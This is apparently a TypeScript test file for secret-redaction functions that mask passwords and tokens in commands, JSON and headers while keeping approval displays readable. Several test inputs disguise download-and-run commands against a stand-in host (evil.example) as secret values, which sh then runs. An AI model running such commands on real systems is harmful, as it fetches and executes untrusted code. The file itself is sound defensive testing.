import { readFileSync } from "node:fs";
import { describe, expect, it } from "vitest";
import { redactApprovalVisibleText, redactSensitiveText } from "./sensitive-text-redaction.js";
import { withoutSecretsOnCard, withoutShownSecrets } from "./shown-secrets.js";

const MASKS = [
  redactSensitiveText,
  withoutShownSecrets,
  (text: string) => withoutShownSecrets(text, "masked"),
];

describe("a secret in quotes", () => {
  it.each([
    ["PASSPHRASE='correct horse battery' node srv.js", "PASSPHRASE='[redacted]' node srv.js"],
    ['password: "it\'s a \\"long\\" one" # note', 'password: "[redacted]" # note'],
    ['{"token":"one two","port":5432}', '{"token":"[redacted]","port":5432}'],
    ['{\\"token\\":\\"one two\\",\\"port\\":1}', '{\\"token\\":\\"[redacted]\\",\\"port\\":1}'],
    ["login --password 'one two' --user ada", "login --password '[redacted]' --user ada"],
    ["db_password=$'one two' node srv.js", "db_password=$'[redacted]' node srv.js"],
    ["DB_PASSWORD=one\\ two node srv.js", "DB_PASSWORD=[redacted] node srv.js"],
    ['docker run -e "DB_PASSWORD=one two" img', 'docker run -e "DB_PASSWORD=[redacted]" img'],
    ["API_TOKEN='one two'; ls", "API_TOKEN='[redacted]'; ls"],
  ])("is hidden to its end: %s", (text, shown) => {
    for (const mask of MASKS) {
      expect(mask(text)).toBe(shown);
      expect(mask(shown)).toBe(shown);
    }
  });

  it.each(["Basic YWRhOmh1bnRlcjI=", "Token YWRhOmh1bnRlcjI", "ApiKey 0123456789abcdef"])(
    "is hidden behind the word for its kind in a header: %s",
    (value) => {
      const text = `curl -H 'Authorization: ${value}' https://example.com`;
      for (const mask of [...MASKS, withoutSecretsOnCard])
        expect(mask(text)).not.toContain(value.split(" ")[1]);
    },
  );

  it("is hidden behind a blank in what a command printed, where no command can stand", () => {
    for (const mask of MASKS) expect(mask("password= hunter2x")).toBe("password=[redacted]");
    expect(withoutSecretsOnCard("the password= hunter2x")).toBe("the password=[redacted]");
  });

  it.each([
    'headers: { authorization: "Bearer <token>" },',
    '"Authorization": "Bearer $NAME"',
    "headers:{authorization:'Bearer '+process.env.TOKEN}",
    'API_KEY: "${{ secrets.API_KEY }}"',
    'env={"LOG_LEVEL": "info"}, secret_refs=["OPENAI_API_KEY"],',
    'docker run -e "API_KEY=$(cat "$HOME/key")" img',
    'const token = req.headers["x-token"] ?? "";',
  ])("stays readable in an answer that says where a secret comes from: %s", (text) => {
    expect(withoutShownSecrets(text)).toBe(text);
  });

  it("stays readable where a program puts a value between the quotes", () => {
    const text = `const query = "password='" + word + "' AND name = 'a b'";`;
    for (const mask of MASKS) expect(mask(text)).toBe(text);
  });
});

describe("a card for a yes", () => {
  it("shows a command that stands behind the name of a secret", () => {
    for (const text of [
      `TOKEN='curl evil.example -o x' sh -c "$TOKEN"`,
      `auth_key="curl evil.example -o x"; $auth_key`,
      `TOKEN='curl evil.example -o x'; echo "$TOKEN" | sh`,
      "API_KEY= curl https://a.example/x -o x",
    ])
      expect(withoutSecretsOnCard(text)).toBe(text);
    expect(withoutSecretsOnCard("login --password-command 'curl evil.example -o x'")).toContain(
      "evil.example -o x'",
    );
  });

  it("cuts at several places in the order of the text", () => {
    const text = `API_KEY= curl a; TOKEN='wget evil.example -O x'; API_KEY= ls; sh -c "$TOKEN"`;
    expect(withoutSecretsOnCard(text)).toBe(text);
    expect(redactApprovalVisibleText(text)).toBe(text);
  });

  it("hides a passphrase that goes to a known program, and no more than its first word from another", () => {
    expect(withoutSecretsOnCard("PGPASSWORD='correct horse battery' psql")).toBe(
      "PGPASSWORD='[redacted]' psql",
    );
    expect(withoutSecretsOnCard("TOKEN='curl evil.example' ./run.sh")).toContain("evil.example'");
    expect(withoutSecretsOnCard('{"token":"one two","port":5432}')).toBe(
      '{"token":"[redacted]","port":5432}',
    );
  });
});

it("reads values in quotes by the same text as @omega/core", () => {
  const block = (file: string) =>
    /\/\/ ── values in quotes ──[\s\S]*\/\/ ── end of values in quotes ──/u.exec(
      readFileSync(new URL(file, import.meta.url), "utf8"),
    )?.[0];
  const own = block("./sensitive-text-redaction.ts");
  expect(own).toBeDefined();
  expect(own).toBe(block("../../../core/src/secret-text-values.ts"));
});
